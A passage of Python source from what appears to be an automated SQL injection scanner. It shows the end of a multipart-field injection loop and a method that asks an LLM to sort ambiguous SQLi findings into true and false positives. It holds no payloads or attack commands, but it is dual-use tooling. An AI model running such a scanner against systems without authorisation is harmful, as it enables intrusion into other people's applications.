                        logger.debug(f"Multipart field injection error: {e}")
                        continue

                    if results:
                        break  # Found for this field
                if results:
                    break  # Found, stop field iteration

        except Exception as e:
            logger.error(f"Multipart injection scan error for {url}: {e}")

        return results

    # ══════════════════════════════════════════════════════════
    #  v9.6: LLM POST-SCAN SQLI RESULT VALIDATION
    # ══════════════════════════════════════════════════════════

    async def _llm_validate_sqli_results(
        self, results: List["SQLiResult"],
    ) -> List["SQLiResult"]:
        """Use the LLM to validate ambiguous SQLi findings.

        High-confidence results (>=0.80) and strong injection types (error, union)
        are kept as-is.  Only results with confidence < 0.80 AND weaker types
        (boolean, time, orderby, etc.) are sent to the LLM for a second opinion.

        The LLM receives the URL, parameter, injection type, payload, DBMS,
        and the response evidence.  It classifies each as TRUE_POSITIVE or
        FALSE_POSITIVE.  If FALSE_POSITIVE, the result is removed.

        Fail-open: on any error, all original results are returned.
        """
        try:
            import llm_client
        except ImportError:
            return results

        if not await llm_client.is_available():
            return results

        # Split into confident and ambiguous
        confident = []
        ambiguous = []
        _STRONG_TYPES = {"error", "union"}
        for r in results:
            if r.confidence >= 0.80 or r.injection_type in _STRONG_TYPES:
                confident.append(r)
            else:
                ambiguous.append(r)

        if not ambiguous:
            return results

        _SYS = (
            "You are a SQL injection security analyst. Evaluate whether "
            "each finding is a real SQL injection or a false positive. "
            "Consider the injection type, payload, DBMS, and evidence."
        )

        lines = []
        for i, r in enumerate(ambiguous[:10]):  # Cap at 10
            lines.append(
                f"[{i}] URL={r.url[:100]} param={r.parameter} "
                f"type={r.injection_type} dbms={r.dbms} "
                f"confidence={r.confidence:.2f} payload={r.payload_used[:80]}"
            )
            if r.error_message:
                lines.append(f"    evidence: {r.error_message[:120]}")

        prompt = (
            "For each finding below, reply with ONLY its index and verdict.\n"
            "Example:\n[0] TRUE_POSITIVE\n[1] FALSE_POSITIVE\n\n"
            "Findings:\n" + "\n".join(lines)
        )

        raw = await llm_client.ask(prompt, system=_SYS, temperature=0.1, max_tokens=256)
        if not raw:
            return results

        # Parse verdicts
        import re as _re
        keep_idx = set(range(len(ambiguous)))
        for line in raw.strip().splitlines():
            m = _re.match(r'\[(\d+)\]\s*(TRUE_POSITIVE|FALSE_POSITIVE)', line.strip())
            if m:
                idx = int(m.group(1))
                verdict = m.group(2)
                if verdict == "FALSE_POSITIVE" and idx < len(ambiguous):
                    keep_idx.discard(idx)
                    logger.info(
                        f"[LLM] SQLi FP removed: {ambiguous[idx].url[:60]} "
                        f"param={ambiguous[idx].parameter} type={ambiguous[idx].injection_type}"
                    )

        filtered_ambiguous = [ambiguous[i] for i in sorted(keep_idx)]
        removed = len(ambiguous) - len(filtered_ambiguous)
        if removed:
            logger.info(f"[LLM] SQLi validation: removed {removed}/{len(ambiguous)} false positives")

        return confident + filtered_ambiguous
